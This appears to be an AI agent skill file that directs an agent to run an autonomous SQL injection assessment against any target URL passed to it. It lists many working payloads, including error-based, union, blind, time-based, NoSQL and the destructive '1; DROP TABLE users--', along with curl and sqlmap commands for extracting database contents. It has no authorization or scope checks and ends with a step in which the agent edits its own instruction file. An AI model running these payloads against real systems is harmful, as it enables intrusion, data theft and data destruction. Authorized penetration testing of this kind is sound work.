# SQLi — SQL Injection

Target: $ARGUMENTS

You are executing a full SQL Injection assessment covering Error-based, Union-based, Blind Boolean, Blind Time-based, and Out-of-Band SQLi. Work autonomously. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the skill root (or ~/.claude/config.json).
  If missing or unreadable, use built-in defaults:
  - reportDir         = ~/Claude/reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "sqli"
- TARGET_URL    = full URL from $ARGUMENTS
- TARGET_DOMAIN = domain only extracted from TARGET_URL
- REPORT_BASE   = config.reportDir
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

### Find Injection Points
Crawl the target and find:

**URL parameters:**
```
id, user_id, product_id, category, search, q, query, name, order, sort,
filter, page, limit, offset, type, status, date, from, to, ref, key,
username, email, token, lang, locale, format, view, action
```

**POST body parameters** (forms, login, search, registration, checkout)

**HTTP headers:**
```
User-Agent, Referer, X-Forwarded-For, Cookie values,
X-Custom-Header, Accept-Language, Authorization header values
```

**JSON/XML API body fields**

---

## Phase 3 — Attack

Test each injection point with the payloads below. Use curl for all tests.

### Detection Payloads (trigger errors or behavioral difference)
```
'
''
`
')
'))
')--
'--
' OR '1'='1
' OR 1=1--
" OR "1"="1
; SELECT 1--
1; DROP TABLE users--
1 AND 1=1
1 AND 1=2
1' AND '1'='1
1' AND '1'='2
```

### Error-Based Payloads (MySQL)
```
' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--
' AND UPDATEXML(1,CONCAT(0x7e,VERSION()),1)--
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
' AND exp(~(SELECT * FROM (SELECT VERSION())x))--
```

### Error-Based Payloads (MSSQL)
```
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
'; SELECT 1/0--
' AND 1=(SELECT TOP 1 CAST(table_name AS INT) FROM information_schema.tables)--
```

### Error-Based Payloads (PostgreSQL)
```
' AND 1=CAST(version() AS INT)--
' AND 1=(SELECT CAST(version() AS INT))--
'; SELECT pg_sleep(5)--
```

### Union-Based Payloads
First determine number of columns:
```bash
# Test with increasing ORDER BY until error:
?id=1 ORDER BY 1--
?id=1 ORDER BY 2--
?id=1 ORDER BY 3--   # Error here = 2 columns

# Then UNION SELECT:
?id=-1 UNION SELECT NULL--
?id=-1 UNION SELECT NULL,NULL--
?id=-1 UNION SELECT NULL,NULL,NULL--

# Once column count known, extract data:
?id=-1 UNION SELECT 1,version(),3--
?id=-1 UNION SELECT 1,database(),3--
?id=-1 UNION SELECT 1,user(),3--
?id=-1 UNION SELECT 1,table_name,3 FROM information_schema.tables--
```

### Boolean Blind Payloads
```bash
# True condition (returns normal response):
?id=1 AND 1=1--
# False condition (returns empty/different response):
?id=1 AND 1=2--

# Extract data character by character:
?id=1 AND SUBSTRING(version(),1,1)='5'--
?id=1 AND ASCII(SUBSTRING(database(),1,1))>90--
?id=1 AND (SELECT COUNT(*) FROM information_schema.tables)>5--
```

### Time-Based Blind Payloads (measure response time)
```bash
# MySQL (5 second delay = vulnerable):
?id=1 AND SLEEP(5)--
?id=1' AND SLEEP(5)--

# MSSQL:
?id=1; WAITFOR DELAY '0:0:5'--

# PostgreSQL:
?id=1; SELECT pg_sleep(5)--

# Oracle:
?id=1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
```

Execute with timing check:
```bash
time curl -s "https://target.com/endpoint?id=1 AND SLEEP(5)--" -o /dev/null
# If elapsed time is ~5s = time-based SQLi confirmed
```

### Second-Order / Stored SQLi
Test fields that store input then use it in SQL later:
- Registration username/email → used in profile page SQL
- Password reset token → used in lookup SQL
- Order notes → used in admin search SQL

### NoSQL Injection (MongoDB)
```
?username[$ne]=invalid&password[$ne]=invalid
?username[$regex]=.*&password[$regex]=.*
?id[$gt]=0
{"$where": "this.username == 'admin'"}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```

### Automated Confirmation
If manual payloads show promise, run sqlmap for confirmation:
```bash
sqlmap -u "https://target.com/endpoint?id=1" --batch --level=3 --risk=2 --dbs 2>&1 | tail -50
sqlmap -u "https://target.com/endpoint" --data="param=1" --batch --level=3 --risk=2 --dbs 2>&1 | tail -50
```

---

## Phase 4 — Confirm

Confirmation criteria:
- Error message containing SQL syntax error / database version / table names
- UNION SELECT returns data from database (version, user, database name)
- Boolean blind: true condition and false condition return measurably different responses
- Time-based: SLEEP(5) causes ~5 second response delay confirmed via timing
- sqlmap reports "parameter is vulnerable"

Record: endpoint, parameter, database type, payload that confirmed, evidence.

---

## Phase 5 — Report

If no confirmed findings: print "No confirmed SQL Injection vulnerabilities found on {TARGET_DOMAIN}" and stop.

For each confirmed finding write to REPORT_FILE:

```markdown
# SQL Injection ({type: Error/Union/Blind Boolean/Time-based}) — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{What parameter is injectable, database type detected}

## Vulnerable Endpoint
{full URL with parameter}

## Proof of Concept

### Detection
```bash
{curl command showing initial detection}
```

### Exploitation
```bash
{curl command extracting actual data / confirming timing}
```

### Raw HTTP Request
```
{full raw request}
```

### Response Evidence
```
{error message / extracted data / timing measurement}
```

## Database Information Extracted
- Database type: {MySQL/MSSQL/PostgreSQL/Oracle}
- Database version: {if retrieved}
- Current database: {if retrieved}
- Current user: {if retrieved}

## Impact
{Concrete — e.g., "Full database read/write access. Attacker can dump all user credentials, modify records, and potentially execute OS commands via INTO OUTFILE or xp_cmdshell"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3 Vector: {vector}
- CVSS v3 Score: {score}

## Remediation
{Specific — parameterized queries / prepared statements, never concatenate user input into SQL, WAF as defense-in-depth only}
```

---

## Phase 6 — Self-Update

If a payload or technique confirmed a finding not already in this skill file, append it to the appropriate section in C:\Users\Harikrishna_Valugond\.claude\commands\sqli.md.
